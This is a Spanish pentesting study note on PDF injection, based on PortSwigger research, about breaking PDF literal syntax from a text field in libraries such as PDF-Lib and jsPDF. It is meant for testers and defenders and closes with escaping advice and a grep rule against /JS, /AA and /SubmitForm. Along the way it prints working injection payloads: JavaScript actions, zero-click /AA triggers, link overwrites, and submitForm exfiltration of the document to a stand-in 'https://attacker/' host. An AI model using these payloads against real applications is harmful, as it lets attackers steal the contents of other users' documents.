---
tags:
  - Web/Red-Team
  - PDF-Injection
  - Pentesting/Explotacion
Descripción: "La otra mitad de la clase: romper la sintaxis del PDF desde un campo de texto para inyectar acciones que se ejecutan en quien abre el fichero"
Fecha de actualización: 2026-12-27
Nota previa: "[[02 - Explotación de la generación de PDF]]"
Nota siguiente: "[[04 - Arsenal de herramientas para PDF Injection]]"
Area: "[[PDF Injection.base|PDF Injection]]"
---

Las notas `01`-`02` atacan al **servidor** que genera el PDF. Esta ataca a **quien lo abre**. <mark style="background: #ADCCFFA6;">La técnica —*PDF injection*, documentada por Gareth Heyes en PortSwigger Research— consiste en romper la sintaxis del propio documento PDF desde un campo de texto</mark>, igual que un XSS rompe la sintaxis del HTML. Es la clase que las librerías "seguras" —las que no aceptan HTML— no previenen.

# Por qué existe: el PDF tiene literales, y los literales se pueden cerrar

Un PDF es texto estructurado. El contenido de una página vive en *streams* con operadores, y el texto va dentro de **literales entre paréntesis**:

```text
BT
/F1 24 Tf
100 700 Td
(Factura a nombre de Samuel) Tj
ET
```

Si la librería inserta el valor del usuario ahí sin escapar, un `)` cierra el literal y lo que sigue se interpreta como **sintaxis PDF**. Idéntico al mecanismo de cualquier inyección: salir del contexto de datos y entrar en el de código.

La segunda superficie son las **anotaciones**, donde el enlace de una URL va en un `/URI`:

```text
/Annots [ << /Type /Annot /Subtype /Link /A << /S /URI /URI (https://ejemplo.com) >> >> ]
```

Cerrar ese literal permite reemplazar la acción entera.

> [!warning]+ Las librerías vulnerables son las que *no* usan HTML
> Contraintuitivo y central: PDF-Lib y jsPDF construyen el PDF por API, sin pasar por HTML, así que son inmunes a toda la clase A. Y precisamente por eso nadie las revisa. <mark style="background: #FF5582A6;">PortSwigger encontró la inyección en `PDFString.of` de **PDF-Lib** (>52.000 descargas semanales) y en la propiedad `url` de `createAnnotation` de **jsPDF** (>250.000)</mark>. "No acepta HTML" no es "no es inyectable".

# Confirmar la inyección

El sondeo es un paréntesis, y la confirmación se lee en el fichero, no en la pantalla:

```text
Entrada:  Samuel)
```

```shell-session
$ qpdf --qdf --object-streams=disable out.pdf - | grep -n "Samuel"
```

| Qué ves en el PDF descomprimido | Qué significa |
| - | - |
| `(Samuel\))` | <mark style="background: #FF5582A6;">Escapado correctamente</mark>: no inyectable |
| `(Samuel))` | <mark style="background: #FFB86CA6;">Paréntesis sin escapar: inyectable</mark> |
| El PDF se corrompe o no abre | También inyectable — rompiste la sintaxis |
| Tu texto en un stream comprimido | Inyectable, pero hay que descomprimir para verlo |

<mark style="background: #8000E1A6;">Un PDF que deja de abrirse ante un `)` es un hallazgo, no un fallo del ataque</mark>: significa que controlas la estructura del fichero.

Conviene probar también la barra invertida, que es el carácter de escape del formato: un `\` final puede anular el escape del `)` que la librería sí añade.

# Qué se consigue

## JavaScript en el lector

El `payload` de referencia de PortSwigger cierra el literal y el diccionario, inyecta una acción de JavaScript y reabre lo que cerró:

```text
/blah)>>/A<</S/JavaScript/JS(app.alert(1);)/Type/Action>>/>>(
```

```text
Estructura:  ...(/blah  )  >>  /A<</S/JavaScript/JS(app.alert(1);)/Type/Action>>  /  >>  (...
             ──────────  ─┘   └──────────── lo inyectado ─────────────────────┘      └ reabre
```

<mark style="background: #FFB86CA6;">Si el lector lo ejecuta, hay ejecución de JavaScript en el contexto del documento</mark>, con acceso a la API de Acrobat: lectura del contenido, envío de formularios y peticiones de red.

## Robo del contenido del documento

El impacto real en la mayoría de los casos, y el que convierte el hallazgo en algo serio: el JavaScript del documento puede leer el documento entero y mandarlo fuera. La API de Acrobat recorre el texto palabra a palabra con `getPageNthWord`, y `submitForm` lo exfiltra:

```text
this.submitForm({ cURL: 'https://attacker/', cSubmitAs: 'PDF' })
```

> [!danger]+ Por qué esto importa más de lo que parece
> Los PDFs generados por aplicaciones contienen justamente lo que el atacante quiere: facturas con datos de clientes, informes médicos, extractos bancarios, contratos. <mark style="background: #FF5582A6;">Si el atacante puede inyectar en el PDF de **otro** usuario —porque el campo lo rellena él, como el nombre de un remitente o el concepto de una transferencia—, el PDF se convierte en un exfiltrador del documento de la víctima</mark>. Ese es el escenario que hay que buscar: no "puedo inyectar en mi propio PDF", sino "puedo inyectar en el que recibe otro".

## Exfiltración sin JavaScript

Si el lector bloquea el JS, el formato tiene su propio mecanismo de envío. `/S/SubmitForm` con el bit `SubmitPDF` (`/Flags 256`, tabla 237 de PDF32000_2008) manda el documento sin una línea de script:

```text
/blah)>>/A<</S/SubmitForm/F(https://attacker/)/Flags 256>>/>>(
```

<mark style="background: #8000E1A6;">Es la variante que sobrevive a la mayoría de las mitigaciones</mark>, porque no es "JavaScript en un PDF" sino una característica nativa del formato, pensada para formularios.

Y para SSRF ciega desde el cliente, un campo de texto (`/FT/Tx`) con una acción de envío a una URL propia confirma el canal aunque no se vea nada en pantalla.

## Reescritura de enlaces y ejecución automática

| Objetivo | `Payload` |
| - | - |
| Sobrescribir la URL de un enlace (Chrome) | `/blah)>>/A<</S/URI/URI(https://attacker/)>>/>>(` |
| Ejecutar al abrir la página | `/AA <</PV <</S/JavaScript/JS(…)>> >>` |
| Ejecutar al cerrarla | `/AA <</PC <</S/JavaScript/JS(…)>> >>` |
| Ejecutar al pasar el ratón (Chrome) | `/AA <</E <</S/JavaScript/JS(…)>> >>` |

<mark style="background: #FFB8EBA6;">`/AA` con `/PV` es lo que convierte el ataque en *zero-click***</mark>: no hace falta que la víctima pulse nada, basta con que la página sea visible.

# La diferencia entre lectores

El techo depende por completo de **quién abre el PDF**, y conviene medirlo antes de prometer impacto en un informe:

| Lector | JavaScript | Peculiaridades |
| - | - | - |
| **Adobe Acrobat** | ✅ completo | API completa (`submitForm`, `getPageNthWord`); pide permiso para salir a la red |
| **Chrome (PDFium)** | ⚠️ limitado | Necesita `/Subtype/Widget` con `/Parent<</FT/Btn/T(A)>>` para activar la acción; permite sobrescribir URIs y el `mouseover` por `/AA /E` |
| **Firefox (PDF.js)** | ⚠️ muy limitado | Soporte parcial, deshabilitado por defecto en muchas versiones |
| Previsualizadores (Gmail, Slack, macOS Quick Look) | ❌ | Renderizan sin ejecutar |

> [!warning]+ Mide el lector real, no el tuyo
> Un `payload` que dispara un `alert` en Acrobat puede no hacer nada en Chrome, y la mayoría de usuarios abre los PDFs **en Chrome**. <mark style="background: #FF5582A6;">Antes de reportar, prueba en el lector que usará la víctima</mark> y dilo en el informe. Un triador que abre el PoC en Chrome y no ve nada cierra el ticket. Si solo funciona en Acrobat, dilo tú primero: el hallazgo sigue siendo válido, pero su severidad depende de esa condición, y adelantarte es lo que mantiene la credibilidad del reporte.

> [!info]+ Histórico
> Adobe parcheó en `APSB20-75` el abuso de `CBSharedReviewIfOfflineDialog` que permitía exfiltrar sin interacción del usuario. Los `payloads` y los PDFs de ejemplo de la investigación están en [`PortSwigger/portable-data-exfiltration`](https://github.com/PortSwigger/portable-data-exfiltration).

# Prevención

La defensa es escapar los literales PDF —`\)`, `\(`, `\\`— en el punto donde la librería inserta el valor, exactamente como se escapa HTML. Y en el lado del consumidor:

- **Mantener la librería al día**: PDF-Lib y jsPDF corrigieron los fallos reportados por PortSwigger.
- **Normalizar el PDF antes de entregarlo**: `qpdf --qdf` y volver a serializar, o regenerarlo, elimina los objetos inyectados.
- **Rechazar acciones en la salida**: un PDF generado por una aplicación de facturación no tiene ninguna razón para contener `/JS`, `/AA`, `/SubmitForm` ni `/Launch`. <mark style="background: #FFB86CA6;">Un `grep` por esos tokens antes de entregar el fichero es un control de una línea</mark>:

```shell-session
$ qpdf --qdf --object-streams=disable out.pdf - | grep -qE '/JS|/AA|/SubmitForm|/Launch' \
    && echo "RECHAZAR: el PDF contiene una acción"
```

> [!info]+ Fuentes
> [*"Portable Data exFiltration: XSS for PDFs"* — Gareth Heyes, PortSwigger Research (10-dic-2020, act. 28-may-2024)](https://portswigger.net/research/portable-data-exfiltration) · PDFs y `payloads` de ejemplo: [`PortSwigger/portable-data-exfiltration`](https://github.com/PortSwigger/portable-data-exfiltration) · bit `SubmitPDF` y tabla 237: [ISO 32000-1:2008 (PDF32000_2008)](https://opensource.adobe.com/dc-acrobat-sdk-docs/pdfstandards/PDF32000_2008.pdf) · [Adobe — APSB20-75](https://helpx.adobe.com/security/products/acrobat/apsb20-75.html).
